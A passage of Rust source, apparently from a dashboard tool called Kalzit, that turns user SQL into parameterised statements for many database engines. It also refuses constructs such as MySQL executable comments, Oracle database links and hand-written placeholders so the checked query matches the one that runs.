/// Whether every row that passes `condition` passes the filter marker.
fn narrows_by_the_filter(condition: &Expr) -> bool {
    match condition {
        Expr::Nested(inner) => narrows_by_the_filter(inner),
        Expr::BinaryOp { left, op: BinaryOperator::And, right } => {
            narrows_by_the_filter(left) || narrows_by_the_filter(right)
        }
        Expr::BinaryOp { left, op: BinaryOperator::Eq, .. } => {
            matches!(left.as_ref(), Expr::Identifier(i) if i.value == FILTER_MARKER)
        }
        _ => false,
    }
}

/// The column of `select`'s tables that its result shows as `shown` (`plain_column`).
fn selected_column(
    select: &Select,
    order_by: Option<&OrderBy>,
    places_known: bool,
    engine: Engine,
    shown: &str,
) -> Option<String> {
    // The name as the engine reads it: it folds a name without quotes.
    let read = |ident: &Ident| match engine {
        _ if ident.quote_style.is_some() => ident.value.clone(),
        Engine::Postgres | Engine::DataFusion => ident.value.to_lowercase(),
        Engine::Oracle | Engine::Snowflake => ident.value.to_uppercase(),
        _ => ident.value.clone(),
    };
    let is_shown = |name: &str| name == shown || (any_case(engine) && name.to_lowercase() == shown.to_lowercase());
    let one_table = match select.from.as_slice() {
        [from] if from.joins.is_empty() && !matches!(from.relation, TableFactor::NestedJoin { .. }) => {
            Some(&from.relation)
        }
        _ => None,
    };
    // `t.column` where `t` is the only table: with several, the bare name in the filter could be
    // another table's column.
    let of_the_table = |table: &Ident| {
        one_table.is_some_and(|relation| match (factor_alias(relation), relation) {
            (Some(alias), _) => read(&alias.name) == read(table),
            (None, TableFactor::Table { name, .. }) => {
                matches!(name.0.last(), Some(ObjectNamePart::Identifier(last)) if read(last) == read(table))
            }
            _ => false,
        })
    };
    let bare = |expr: &Expr| match expr {
        Expr::Identifier(column) => Some(read(column)),
        Expr::CompoundIdentifier(parts) => match parts.as_slice() {
            [table, column] if of_the_table(table) => Some(read(column)),
            _ => None,
        },
        _ => None,
    };
    let (mut found, mut star, mut unnamed) = (None, false, false);
    for item in &select.projection {
        match item {
            SelectItem::UnnamedExpr(expr) => match bare(expr) {
                Some(name) if is_shown(&name) => found = Some(name),
                Some(_) => {}
                None => unnamed = true,
            },
            SelectItem::ExprWithAlias { expr, alias } if is_shown(&read(alias)) => match bare(expr) {
                Some(name) if name == read(alias) => found = Some(name),
                _ => return None,
            },
            SelectItem::ExprWithAlias { .. } => {}
            SelectItem::Wildcard(options) if *options == WildcardAdditionalOptions::default() => star = true,
            _ => return None,
        }
    }
    let from_star = (star && !unnamed && one_table.is_some()).then(|| shown.to_string());
    let name = found.or(from_star)?;
    let is_column = |expr: &Expr| bare(expr).is_some_and(|n| is_shown(&n));
    rows_stand_alone(select, order_by, places_known && !star, engine, is_column).then_some(name)
}

/// Functions that read nothing but their arguments and the clock. Any other may be an aggregate, one a user
/// made included, or count rows.
const ROW_FUNCTIONS: &[&str] = &[
    NAME_MARKER,
    "abs",
    "ascii",
    "atan",
    "bit_length",
    "btrim",
    "ceil",
    "ceiling",
    "char_length",
    "character_length",
    "chr",
    "clock_timestamp",
    "coalesce",
    "concat",
    "concat_ws",
    "convert",
    "cos",
    "curdate",
    "current_date",
    "current_datetime",
    "current_time",
    "current_timestamp",
    "curtime",
    "date",
    "date_add",
    "date_diff",
    "date_format",
    "date_part",
    "date_sub",
    "date_trunc",
    "dateadd",
    "datediff",
    "datename",
    "datepart",
    "datetime",
    "datetrunc",
    "day",
    "dayofmonth",
    "dayofweek",
    "decode",
    "exp",
    "extract",
    "floor",
    "format",
    "format_date",
    "format_datetime",
    "format_timestamp",
    "from_unixtime",
    "getdate",
    "getutcdate",
    "greatest",
    "hex",
    "hour",
    "if",
    "ifnull",
    "iif",
    "initcap",
    "instr",
    "isnull",
    "julianday",
    "lcase",
    "least",
    "left",
    "len",
    "length",
    "ln",
    "localtime",
    "localtimestamp",
    "log",
    "log10",
    "log2",
    "lower",
    "lpad",
    "ltrim",
    "md5",
    "minute",
    "mod",
    "month",
    "now",
    "now64",
    "nullif",
    "nvl",
    "nvl2",
    "octet_length",
    "pow",
    "power",
    "quarter",
    "regexp_replace",
    "regexp_substr",
    "repeat",
    "replace",
    "reverse",
    "right",
    "round",
    "rpad",
    "rtrim",
    "safe_cast",
    "second",
    "sign",
    "sin",
    "split_part",
    "sqrt",
    "statement_timestamp",
    "str_to_date",
    "strftime",
    "substr",
    "substring",
    "sysdate",
    "sysdatetime",
    "sysdatetimeoffset",
    "systimestamp",
    "sysutcdatetime",
    "tan",
    "timestamp_diff",
    "timestamp_trunc",
    "to_char",
    "to_date",
    "to_number",
    "to_timestamp",
    "tochar",
    "todate",
    "today",
    "tofloat64",
    "tohour",
    "toint64",
    "tostartofday",
    "tostartofhour",
    "tostartofinterval",
    "tostartofminute",
    "tostartofmonth",
    "tostartofweek",
    "tostring",
    "tounixtimestamp",
    "toyear",
    "transaction_timestamp",
    "translate",
    "trim",
    "trunc",
    "truncate",
    "try_cast",
    "try_convert",
    "typeof",
    "ucase",
    "unix_timestamp",
    "upper",
    "utc_date",
    "utc_time",
    "utc_timestamp",
    "week",
    "weekday",
    "year",
    "yesterday",
];

/// Whether each row of the result comes from rows that hold one value of the column (`is_column`)
/// only, so that a filter on it takes whole rows away and changes none of the others: a sum over
/// the table, or a rank in it, would be another number next to the same rows. Grouped or
/// `DISTINCT ON`, the column is one of those named there; a window has it in its `PARTITION BY`.
/// `GROUP BY 1` counts while the places in the list are known.
fn rows_stand_alone(
    select: &Select,
    order_by: Option<&OrderBy>,
    places_known: bool,
    engine: Engine,
    is_column: impl Fn(&Expr) -> bool,
) -> bool {
    // `GROUP BY ALL` and the totals of `WITH ROLLUP` are left out.
    let GroupByExpr::Expressions(groups, modifiers) = &select.group_by else { return false };
    if !modifiers.is_empty() {
        return false;
    }
    let at_place = |expr: &Expr| {
        let place = expr.to_string().parse::<usize>().ok().filter(|_| places_known);
        match place.and_then(|n| select.projection.get(n.checked_sub(1)?)) {
            Some(SelectItem::UnnamedExpr(expr) | SelectItem::ExprWithAlias { expr, .. }) => is_column(expr),
            _ => false,
        }
    };
    let names_it = |exprs: &[Expr]| exprs.iter().any(|e| is_column(e) || at_place(e));
    let grouped = !groups.is_empty();
    if grouped && !names_it(groups) {
        return false;
    }
    if matches!(&select.distinct, Some(Distinct::On(exprs)) if !names_it(exprs)) {
        return false;
    }
    let of_its_row = |function: &Function| match &function.over {
        Some(WindowType::WindowSpec(window)) => {
            window.window_name.is_none() && window.partition_by.iter().any(&is_column)
        }
        Some(WindowType::NamedWindow(_)) => false,
        None => {
            grouped
                || matches!(function.name.0.as_slice(), [ObjectNamePart::Identifier(name)]
                    if ROW_FUNCTIONS.contains(&name.value.to_ascii_lowercase().as_str()))
        }
    };
    let check = |expr: &Expr| {
        let alone = match expr {
            Expr::Function(function) => of_its_row(function),
            // Oracle numbers the rows that pass, MySQL counts in its own variables.
            Expr::Identifier(name) => {
                !(engine == Engine::Oracle && name.value.eq_ignore_ascii_case("rownum")
                    || engine == Engine::MySql && name.value.starts_with('@'))
            }
            _ => true,
        };
        if alone { ControlFlow::Continue(()) } else { ControlFlow::Break(()) }
    };
    visit_expressions(&select.projection, check).is_continue()
        && visit_expressions(&select.having, check).is_continue()
        && visit_expressions(&select.qualify, check).is_continue()
        && order_by.is_none_or(|o| visit_expressions(o, check).is_continue())
}

/// Expands macros and variables into bind parameters and checks the statement.
pub fn prepare(sql: &str, engine: Engine, ctx: &Context<'_>) -> Result<Prepared, Rejected> {
    // NUL marks Kalzit's own placeholders below, so it may not appear in the query itself.
    if sql.contains(MARK) {
        return reject("sql.nul_character", "the query contains a NUL character");
    }
    let pieces = scan(sql, engine)?;
    // A typed query says where filters go; without `$__filter` it would show more than they say.
    if !ctx.filters.is_empty() && !pieces.iter().any(|p| matches!(p, Piece::Filter)) {
        return reject(
            "sql.filter_missing",
            "this dashboard has ad hoc filters for the data source; add $__filter to the WHERE clause",
        );
    }
    // The statement with a marker per bound value; the text sent and the text checked are both
    // made from it, so they differ exactly at the values Kalzit bound and nowhere else.
    let mut out = String::with_capacity(sql.len() + 16);
    let mut binds = Vec::new();
    let mut fill = None;
    let placeholder = |binds: &mut Vec<Bind>, value: Bind| {
        binds.push(value);
        format!("{MARK}{}{MARK}", binds.len())
    };
    for piece in &pieces {
        match piece {
            Piece::Text(t) => out.push_str(t),
            Piece::Comment(comment) => blank(comment, &mut out),
            Piece::TimeFilter(col) if engine == Engine::Sqlite => {
                // SQLite has no time type: a column holds text (ISO 8601 with "T" or a space,
                // with or without a zone) or Unix seconds or milliseconds as numbers. Text
                // compares as a time through julianday (exact to the millisecond, like SQLite's
                // own clock), numbers as Unix milliseconds; comparing as text would cut ISO
                // values with "T" at the edges and match no number at all.
                //
                // In front of that exact test, plain ranges an index on the column can serve:
                // the range in seconds, in milliseconds, and as text from the day before to the
                // day after (zone offsets stay within a day). Each holds at least every value the
                // exact test lets through, so the result is the same, only found faster.
                let (from_ms, to_ms) = (ctx.range.from, ctx.range.to);
                let day = |ms: i64, days: i64, fallback: &str| {
                    chrono::DateTime::from_timestamp_millis(ms.saturating_add(days * 86_400_000))
                        .map_or_else(|| fallback.to_string(), |t| t.format("%Y-%m-%d").to_string())
                };
                let s_lo = placeholder(&mut binds, Bind::Float((from_ms - 1) as f64 / 1000.0));
                let s_hi = placeholder(&mut binds, Bind::Float((to_ms + 1) as f64 / 1000.0));
                let ms_lo = placeholder(&mut binds, Bind::Int(from_ms));
                let ms_hi = placeholder(&mut binds, Bind::Int(to_ms));
                let text_lo = placeholder(&mut binds, Bind::Text(day(from_ms, -1, "")));
                let text_hi = placeholder(&mut binds, Bind::Text(day(to_ms, 2, "~")));
                let exact_lo = placeholder(&mut binds, Bind::Int(from_ms));
                let exact_hi = placeholder(&mut binds, Bind::Int(to_ms));
                let from = placeholder(&mut binds, Bind::Time(from_ms));
                let to = placeholder(&mut binds, Bind::Time(to_ms));
                out.push_str(&format!(
                    "(({col} BETWEEN {s_lo} AND {s_hi} OR {col} BETWEEN {ms_lo} AND {ms_hi} \
                     OR {col} BETWEEN {text_lo} AND {text_hi}) \
                     AND (CASE WHEN typeof({col}) IN ('integer', 'real') \
                     THEN (CASE WHEN abs({col}) > {SQLITE_EPOCH_MS_ABOVE} THEN {col} ELSE {col} * 1000 END) \
                     BETWEEN {exact_lo} AND {exact_hi} \
                     ELSE julianday({col}) BETWEEN julianday({from}) AND julianday({to}) END))"
                ));
            }
            Piece::TimeFilter(col) => {
                let from = placeholder(&mut binds, Bind::Time(ctx.range.from));
                let to = placeholder(&mut binds, Bind::Time(ctx.range.to));
                out.push_str(&format!("({col} BETWEEN {from} AND {to})"));
            }
            Piece::Filter => out.push_str(&filter_sql(engine, ctx, &mut binds, placeholder)?),
            Piece::TimeFrom => out.push_str(&placeholder(&mut binds, Bind::Time(ctx.range.from))),
            Piece::TimeTo => out.push_str(&placeholder(&mut binds, Bind::Time(ctx.range.to))),
            Piece::Interval => out.push_str(&placeholder(&mut binds, Bind::Interval(ctx.interval_ms as i64))),
            Piece::IntervalMs => out.push_str(&placeholder(&mut binds, Bind::Int(ctx.interval_ms as i64))),
            Piece::TimeColumn { col, epoch } => {
                let value = if *epoch { epoch_seconds(engine, col) } else { (*col).to_string() };
                out.push_str(&format!("{value} AS {}", time_alias(engine)));
            }
            Piece::TimeGroup { col, interval, fill: mode, alias } => {
                let seconds = group_seconds(ctx, interval)?;
                out.push_str(&time_group(engine, col, seconds));
                if *alias {
                    out.push_str(&format!(" AS {}", time_alias(engine)));
                }
                if let Some(mode) = mode
                    && fill.is_none()
                {
                    fill = Some(Fill { step_ms: seconds * 1000, mode: *mode, from: ctx.range.from, to: ctx.range.to });
                }
            }
            Piece::UnixEpochFilter { col, nanos } => {
                let (from, to) = if *nanos {
                    (ctx.range.from.saturating_mul(1_000_000), ctx.range.to.saturating_mul(1_000_000))
                } else {
                    (ctx.range.from.div_euclid(1000), ctx.range.to.div_euclid(1000))
                };
                let from = placeholder(&mut binds, Bind::Int(from));
                let to = placeholder(&mut binds, Bind::Int(to));
                out.push_str(&format!("({col} >= {from} AND {col} <= {to})"));
            }
            Piece::UnixEpochFrom => out.push_str(&placeholder(&mut binds, Bind::Int(ctx.range.from.div_euclid(1000)))),
            Piece::UnixEpochTo => out.push_str(&placeholder(&mut binds, Bind::Int(ctx.range.to.div_euclid(1000)))),
            Piece::UnixEpochNanoFrom => {
                out.push_str(&placeholder(&mut binds, Bind::Int(ctx.range.from.saturating_mul(1_000_000))))
            }
            Piece::UnixEpochNanoTo => {
                out.push_str(&placeholder(&mut binds, Bind::Int(ctx.range.to.saturating_mul(1_000_000))))
            }
            Piece::UnixEpochGroup { col, interval, alias } => {
                let seconds = group_seconds(ctx, interval)?;
                out.push_str(&unix_epoch_group(engine, col, seconds));
                if *alias {
                    out.push_str(&format!(" AS {}", time_alias(engine)));
                }
            }
            Piece::Variable(name) => {
                let value = variable(ctx, name)?;
                let values = match value {
                    Value::Array(items) if items.is_empty() => vec![Bind::Null],
                    Value::Array(items) => items.iter().map(|v| scalar(name, v)).collect::<Result<_, _>>()?,
                    other => vec![scalar(name, other)?],
                };
                let parts: Vec<String> = values.into_iter().map(|v| placeholder(&mut binds, v)).collect();
                out.push_str(&parts.join(", "));
            }
            Piece::Identifier(name) => {
                if ctx.identifier_variables.is_some_and(|allowed| !allowed.contains(*name)) {
                    return Err(Rejected::new(
                        "sql.identifier_variable_not_allowed",
                        format!(
                            "variable {name} cannot be an identifier here; only custom and constant dashboard \
                             variables can"
                        ),
                    )
                    .with("name", name));
                }
                let value = variable(ctx, name)?;
                let allowed = ctx.identifiers.ok_or_else(|| {
                    Rejected::new("sql.identifier_needs_schema", "identifier variables need the schema")
                })?;
                let names: Vec<&Value> = match value {
                    Value::Array(items) => items.iter().collect(),
                    other => vec![other],
                };
                if names.is_empty() {
                    return Err(Rejected::new("sql.variable_missing", format!("variable {name} has no value"))
                        .with("name", name));
                }
                let mut quoted = Vec::new();
                for n in names {
                    let Some(n) = n.as_str().filter(|n| allowed.contains(*n)) else {
                        return Err(Rejected::new(
                            "sql.identifier_unknown",
                            format!("variable {name} is not a table or column of this data source"),
                        )
                        .with("name", name));
                    };
                    quoted.push(quote_identifier(engine, n)?);
                }
                out.push_str(&quoted.join(", "));
            }
        }
    }
    if !ctx.filters.is_empty() && binds.len() > most_binds(engine) {
        return Err(Rejected::new(
            "sql.filter_too_many_values",
            format!("the filters name more values than the database takes in one query ({})", most_binds(engine)),
        )
        .with("max", most_binds(engine)));
    }
    let sent = render(&out, &binds, |n, b| engine_placeholder(engine, n, b, false))?;
    let checked = render(&out, &binds, |n, b| engine_placeholder(engine, n, b, true))?;
    check_sent(&checked, engine)?;
    if engine == Engine::ClickHouse {
        same_structure(&sent, &checked)?;
    }
    Ok(Prepared { sql: sent, binds, fill, marked: out })
}

/// Marks a bound value in the statement while it is built (`prepare`).
const MARK: char = '\0';

/// The statement with each marker replaced by `placeholder(n)`.
fn render(marked: &str, binds: &[Bind], placeholder: impl Fn(usize, &Bind) -> String) -> Result<String, Rejected> {
    let mut out = String::with_capacity(marked.len() + 16);
    let mut parts = marked.split(MARK);
    out.push_str(parts.next().unwrap_or_default());
    while let Some(n) = parts.next() {
        let rest = parts.next().ok_or_else(mismatch)?;
        let n: usize = n.parse().map_err(|_| mismatch())?;
        let bind = n.checked_sub(1).and_then(|i| binds.get(i)).ok_or_else(mismatch)?;
        out.push_str(&placeholder(n, bind));
        out.push_str(rest);
    }
    Ok(out)
}

/// The text sent and the text checked must tokenize alike, except that each `?` of the checked
/// text is one ClickHouse parameter `{name:Type}` in the sent one: a guard that the checked
/// statement is the statement ClickHouse runs.
fn same_structure(sent: &str, checked: &str) -> Result<(), Rejected> {
    let tokens = |text: &str| {
        Tokenizer::new(&ClickHouseDialect {}, text).tokenize().map_err(|e| {
            Rejected::new("sql.parse_error", format!("the query could not be checked: {e}")).with("detail", e)
        })
    };
    let (sent, checked) = (tokens(sent)?, tokens(checked)?);
    let mut s = sent.iter();
    for c in &checked {
        let Some(next) = s.next() else { return Err(mismatch()) };
        if matches!(c, Token::Placeholder(p) if p == "?") {
            if *next != Token::LBrace {
                return Err(mismatch());
            }
            // A parameter's type may hold parentheses (`Nullable(String)`), never braces.
            loop {
                match s.next() {
                    Some(Token::RBrace) => break,
                    Some(Token::LBrace) | None => return Err(mismatch()),
                    Some(_) => {}
                }
            }
        } else if next != c {
            return Err(mismatch());
        }
    }
    if s.next().is_some() { Err(mismatch()) } else { Ok(()) }
}

/// The placeholder of the `n`th bound value (counted from 1), as the engine writes it.
fn engine_placeholder(engine: Engine, n: usize, value: &Bind, check: bool) -> String {
    // The checker's parser does not know ClickHouse's `{p1:Int64}`; the checked text has a plain
    // `?` where the sent one has the parameter, inside the same expression (`check`).
    let ch = |ty: &str| if check { "?".to_string() } else { format!("{{p{n}:{ty}}}") };
    // PostgreSQL's dialect reads `$p1` as a placeholder, so DataFusion checks what it sends.
    let df = || format!("$p{n}");
    match engine {
        Engine::Postgres => format!("${n}"),
        Engine::MsSql => format!("@P{n}"),
        Engine::MySql | Engine::Sqlite => "?".to_string(),
        // ClickHouse parses each parameter's text as the type written here. Times travel as Unix
        // milliseconds, intervals as whole seconds where they fit (DateTime columns take no
        // millisecond intervals), else as milliseconds (`clickhouse::param_value`).
        Engine::ClickHouse => match value {
            Bind::Null => ch("Nullable(String)"),
            Bind::Bool(_) => ch("Bool"),
            Bind::Int(_) => ch("Int64"),
            Bind::Float(_) => ch("Float64"),
            Bind::Text(_) => ch("String"),
            Bind::Time(_) => format!("fromUnixTimestamp64Milli({}, 'UTC')", ch("Int64")),
            Bind::Interval(ms) if ms % 1000 == 0 => format!("toIntervalSecond({})", ch("Int64")),
            Bind::Interval(_) => format!("toIntervalMillisecond({})", ch("Int64")),
        },
        // Each parameter is cast, so DataFusion takes the value's own type instead of checking
        // it against one it inferred (a tag column's dictionary type, say).
        Engine::DataFusion => match value {
            Bind::Null => df(),
            Bind::Bool(_) => format!("CAST({} AS BOOLEAN)", df()),
            Bind::Int(_) => format!("CAST({} AS BIGINT)", df()),
            Bind::Float(_) => format!("CAST({} AS DOUBLE)", df()),
            Bind::Text(_) => format!("CAST({} AS VARCHAR)", df()),
            Bind::Time(_) => format!("CAST({} AS TIMESTAMP)", df()),
            Bind::Interval(_) => format!("CAST({} AS INTERVAL)", df()),
        },
        // `oracle::bind_value` sends times as `2026-10-29 12:00:00.000` (UTC) and intervals as
        // seconds; the format is spelled out, so no session setting changes what is read.
        Engine::Oracle => match value {
            Bind::Time(_) => format!("TO_TIMESTAMP(:{n}, 'YYYY-MM-DD HH24:MI:SS.FF3')"),
            Bind::Interval(_) => format!("NUMTODSINTERVAL(:{n}, 'SECOND')"),
            _ => format!(":{n}"),
        },
        // BigQuery takes times as INT64 milliseconds and intervals as INT64 milliseconds turned
        // into an INTERVAL (`bigquery::parameter`).
        Engine::BigQuery => match value {
            Bind::Time(_) => "TIMESTAMP_MILLIS(?)".to_string(),
            Bind::Interval(_) => "INTERVAL ? MILLISECOND".to_string(),
            _ => "?".to_string(),
        },
        // Snowflake reads Unix milliseconds with scale 3; the session runs in UTC. Intervals are
        // text such as `30 seconds` (`interval_words`).
        Engine::Snowflake => match value {
            Bind::Time(_) => "TO_TIMESTAMP_TZ(?, 3)".to_string(),
            _ => "?".to_string(),
        },
        // Databricks: named markers, checked as sent (sqlparser reads `:p1` as a placeholder).
        Engine::Databricks => match value {
            Bind::Time(_) => format!("timestamp_millis(:p{n})"),
            _ => format!(":p{n}"),
        },
    }
}

/// `30 seconds`, `5 minutes`, `250 milliseconds`: an interval as Snowflake and Databricks read
/// it in text (Databricks' `window()` and interval strings).
pub fn interval_words(ms: i64) -> String {
    for (unit, size) in [("day", 86_400_000), ("hour", 3_600_000), ("minute", 60_000), ("second", 1_000)] {
        if ms >= size && ms % size == 0 {
            let n = ms / size;
            return if n == 1 { format!("1 {unit}") } else { format!("{n} {unit}s") };
        }
    }
    if ms == 1 { "1 millisecond".into() } else { format!("{ms} milliseconds") }
}

/// Whether the query uses `${name:identifier}`, so the caller must load the schema first.
pub fn uses_identifier_variables(sql: &str, engine: Engine) -> bool {
    scan(sql, engine).is_ok_and(|p| p.iter().any(|p| matches!(p, Piece::Identifier(_))))
}

fn variable<'v>(ctx: &'v Context<'_>, name: &str) -> Result<&'v Value, Rejected> {
    ctx.variables.get(name).ok_or_else(|| {
        Rejected::new("sql.variable_missing", format!("variable {name} has no value")).with("name", name)
    })
}

fn scalar(name: &str, value: &Value) -> Result<Bind, Rejected> {
    Ok(match value {
        Value::Null => Bind::Null,
        Value::Bool(b) => Bind::Bool(*b),
        Value::Number(n) => match n.as_i64() {
            Some(i) => Bind::Int(i),
            None => Bind::Float(n.as_f64().unwrap_or(f64::NAN)),
        },
        Value::String(s) => Bind::Text(s.clone()),
        Value::Array(_) | Value::Object(_) => {
            return Err(Rejected::new(
                "sql.variable_type",
                format!("variable {name} must be a string, number, boolean or a list of them"),
            )
            .with("name", name));
        }
    })
}

/// A schema name as a quoted identifier. A name with a NUL is refused everywhere (NUL marks
/// bound values in `prepare`); in ClickHouse also one with a backtick, double quote or backslash,
/// as ClickHouse reads escapes inside quoted names that the checker's parser does not; in Oracle
/// one with a double quote, which a quoted Oracle name cannot hold at all.
fn quote_identifier(engine: Engine, name: &str) -> Result<String, Rejected> {
    let refused = |c: &[char]| name.contains(c);
    let quotes_refused = match engine {
        Engine::ClickHouse => refused(&['`', '"', '\\']),
        Engine::Oracle => refused(&['"']),
        Engine::BigQuery => refused(&['`', '\\']),
        Engine::Databricks => refused(&['\\']),
        _ => false,
    };
    if refused(&[MARK]) || quotes_refused {
        return Err(Rejected::new(
            "sql.identifier_characters",
            "this name contains characters Kalzit does not put into a quoted name",
        )
        .with("name", name));
    }
    Ok(name
        .split('.')
        .map(|part| match engine {
            Engine::MySql | Engine::Databricks => format!("`{}`", part.replace('`', "``")),
            Engine::MsSql => format!("[{}]", part.replace(']', "]]")),
            Engine::ClickHouse | Engine::BigQuery => format!("`{part}`"),
            Engine::Postgres | Engine::Sqlite | Engine::DataFusion | Engine::Snowflake | Engine::Oracle => {
                format!("\"{}\"", part.replace('"', "\"\""))
            }
        })
        .collect::<Vec<_>>()
        .join("."))
}

fn is_ident_start(c: char) -> bool {
    c.is_ascii_alphabetic() || c == '_'
}

fn is_ident_char(c: char) -> bool {
    c.is_ascii_alphanumeric() || c == '_'
}

/// Splits the query into pass-through text and substitutions.
fn scan(sql: &str, engine: Engine) -> Result<Vec<Piece<'_>>, Rejected> {
    // MySQL and MariaDB run the content of these comments as SQL. They are refused anywhere in
    // the text, even inside strings, rather than trusting two parsers to agree on where a
    // comment starts.
    if engine == Engine::MySql && (sql.contains("/*!") || sql.contains("/*M!") || sql.contains("/*m!")) {
        return reject("sql.executable_comment", "MySQL executable comments (/*! ... */) are not allowed");
    }
    let bytes = sql.as_bytes();
    let mut pieces = Vec::new();
    let mut text_start = 0;
    let mut before = Before::default();
    let mut i = 0;
    while i < bytes.len() {
        let c = bytes[i];
        if let Some((end, hint)) = comment_at(sql, i, engine)? {
            if !hint {
                pieces.push(Piece::Text(&sql[text_start..i]));
                pieces.push(Piece::Comment(&sql[i..end]));
                text_start = end;
                // Spaces take its place, so it does not separate two strings.
                if sql[before.end..i].trim().is_empty() {
                    before.end = end;
                }
            }
            i = end;
            continue;
        }
        // Strings and quoted names are skipped as a whole.
        if let Some(quoted) = quoted_at(sql, i, engine, &mut before)? {
            i = quoted.end;
            continue;
        }
        let skip_to = match c {
            // Snowflake's parser reads no comments with `#` (the checker's would).
            b'#' if engine == Engine::Snowflake => {
                return reject("sql.hash_comment", "write comments with --; # is not allowed outside strings");
            }
            // `@stage` reads files from a Snowflake stage.
            b'@' if engine == Engine::Snowflake => {
                return reject("sql.stage_reference", "stages (@name) are not allowed; Kalzit reads only tables");
            }
            // BigQuery's named parameters (`@name`); `@@` system variables stay.
            b'@' if engine == Engine::BigQuery
                && bytes.get(i + 1).is_some_and(|b| is_ident_start(*b as char))
                && (i == 0 || bytes[i - 1] != b'@') =>
            {
                return reject("sql.placeholder", "write variables as $name; parameter placeholders are not supported");
            }
            // ClickHouse's `#` comments are not read as comments by the checker's parser, so they are
            // left to it, which refuses them; `--` works in both.
            b'#' if engine == Engine::ClickHouse => {
                return reject("sql.hash_comment", "write comments with --; # is not allowed outside strings");
            }
            b'\r' if bytes.get(i + 1) != Some(&b'\n') => return line_end(),
            // `a$b` is one name in ClickHouse, but Kalzit would read `$b` as a variable.
            b'$' if engine.strict_dollar() && i > 0 && is_ident_char(bytes[i - 1] as char) => {
                return reject("sql.dollar_in_name", "a $ directly after a name is not allowed; leave a space");
            }
            // In Oracle `$` and `#` belong to names (`v$version`), as the checker's parser reads
            // them too: the rest of the name is text, not a variable.
            b'$' | b'#' if engine == Engine::Oracle && i > 0 && is_ident_char(bytes[i - 1] as char) => {
                Some(i + 1 + bytes[i + 1..].iter().position(|b| !oracle_name_char(*b)).unwrap_or(bytes.len() - i - 1))
            }
            // `table@link` reads through a database link from another database.
            b'@' if engine == Engine::Oracle => {
                return reject("sql.database_link", "database links (name@link) are not allowed");
            }
            // ClickHouse query parameters (`{name:Type}`) written by hand would take values Kalzit
            // never binds; Kalzit writes its own.
            b'{' if engine == Engine::ClickHouse && clickhouse_parameter_at(sql, i) => {
                return reject("sql.placeholder", "write variables as $name; parameter placeholders are not supported");
            }
            _ => None,
        };
        if let Some(end) = skip_to {
            i = end;
            continue;
        }
        // ClickHouse here-doc strings (`$$...$$`, `$tag$...$tag$`) may be read differently by
        // ClickHouse and the checker's parser: in ClickHouse a `$` stands only in Kalzit's own
        // `$name`, `${name}` and `$__macro`, and never right before another `$`.
        let heredoc = |end: usize| engine.strict_dollar() && bytes.get(end) == Some(&b'$');
        if c == b'$' && sql[i + 1..].starts_with("__") {
            let (piece, end) = scan_macro(sql, i, engine)?;
            if heredoc(end) {
                return reject_dollar();
            }
            pieces.push(Piece::Text(&sql[text_start..i]));
            pieces.push(piece);
            i = end;
            text_start = end;
            continue;
        }
        if c == b'$' && sql[i + 1..].starts_with('{') {
            let close = sql[i..]
                .find('}')
                .map(|p| i + p)
                .ok_or_else(|| Rejected::new("sql.unclosed_variable", "unclosed ${...}"))?;
            let inner = &sql[i + 2..close];
            let (name, format) = match inner.split_once(':') {
                Some((n, f)) => (n, Some(f)),
                None => (inner, None),
            };
            if !valid_variable_name(name) {
                return Err(Rejected::new(
                    "sql.variable_name_invalid",
                    format!("invalid variable name in ${{{inner}}}"),
                )
                .with("name", inner));
            }
            let piece = match format {
                None => Piece::Variable(name),
                Some("identifier") => Piece::Identifier(name),
                Some(other) => {
                    return Err(Rejected::new(
                        "sql.variable_format_unknown",
                        format!("unknown variable format :{other}; only :identifier exists"),
                    )
                    .with("format", other));
                }
            };
            if heredoc(close + 1) {
                return reject_dollar();
            }
            pieces.push(Piece::Text(&sql[text_start..i]));
            pieces.push(piece);
            i = close + 1;
            text_start = i;
            continue;
        }
        if c == b'$' && sql[i + 1..].chars().next().is_some_and(is_ident_start) {
            let end = sql[i + 1..].find(|ch: char| !is_ident_char(ch)).map_or(sql.len(), |p| i + 1 + p);
            if heredoc(end) {
                return reject_dollar();
            }
            pieces.push(Piece::Text(&sql[text_start..i]));
            pieces.push(Piece::Variable(&sql[i + 1..end]));
            i = end;
            text_start = end;
            continue;
        }
        if c == b'$' && engine.strict_dollar() {
            return reject_dollar();
        }
        // Parameters written by hand would be bound to the wrong values or left unbound.
        let positional = match engine {
            Engine::Postgres => c == b'$' && bytes.get(i + 1).is_some_and(u8::is_ascii_digit),
            Engine::MySql => c == b'?',
            Engine::Sqlite => {
                matches!(c, b'?' | b'$' | b'@')
                    || (c == b':' && sql[i + 1..].chars().next().is_some_and(is_ident_start))
            }
            Engine::MsSql => {
                c == b'@'
                    && matches!(bytes.get(i + 1), Some(b'P' | b'p'))
                    && bytes.get(i + 2).is_some_and(u8::is_ascii_digit)
            }
            Engine::DataFusion => c == b'$' && bytes.get(i + 1).is_some_and(u8::is_ascii_digit),
            Engine::BigQuery | Engine::Snowflake | Engine::Databricks => c == b'?',
            Engine::ClickHouse => false,
            Engine::Oracle => c == b':' && bytes.get(i + 1).is_some_and(|b| b.is_ascii_alphanumeric() || *b == b'_'),
        };
        if positional {
            return reject("sql.placeholder", "write variables as $name; parameter placeholders are not supported");
        }
        // Step over a whole UTF-8 character so slices stay on character boundaries.
        i += sql[i..].chars().next().map_or(1, char::len_utf8);
    }
    pieces.push(Piece::Text(&sql[text_start..]));
    pieces.retain(|p| !matches!(p, Piece::Text("")));
    Ok(pieces)
}

/// The end of the comment that starts at `i`, and whether it is a hint, which is sent as it is.
fn comment_at(sql: &str, i: usize, engine: Engine) -> Result<Option<(usize, bool)>, Rejected> {
    let bytes = sql.as_bytes();
    let rest = &bytes[i..];
    if engine.has_hints() && rest.starts_with(b"/*+") {
        let end = first_block_end(sql, i)?;
        plain_hint(&sql[i + 3..end - 2], engine)?;
        return Ok(Some((end, true)));
    }
    if rest.starts_with(b"/*") {
        // Databricks nests some comments and not others, so there one holds no other.
        if engine == Engine::Databricks {
            let end = first_block_end(sql, i)?;
            if sql[i + 2..end - 1].contains("/*") {
                return reject("sql.nested_comment", "a comment (/* ... */) may not hold another /*");
            }
            return Ok(Some((end, false)));
        }
        let nested = matches!(engine, Engine::Postgres | Engine::MsSql | Engine::ClickHouse | Engine::DataFusion);
        return Ok(Some((skip_block_comment(bytes, i, nested)?, false)));
    }
    let line = match engine {
        Engine::MySql if rest.starts_with(b"--") => line_comment_after_dashes(sql, i + 2)?,
        Engine::MySql | Engine::BigQuery if rest[0] == b'#' => true,
        Engine::Snowflake if rest.starts_with(b"//") => true,
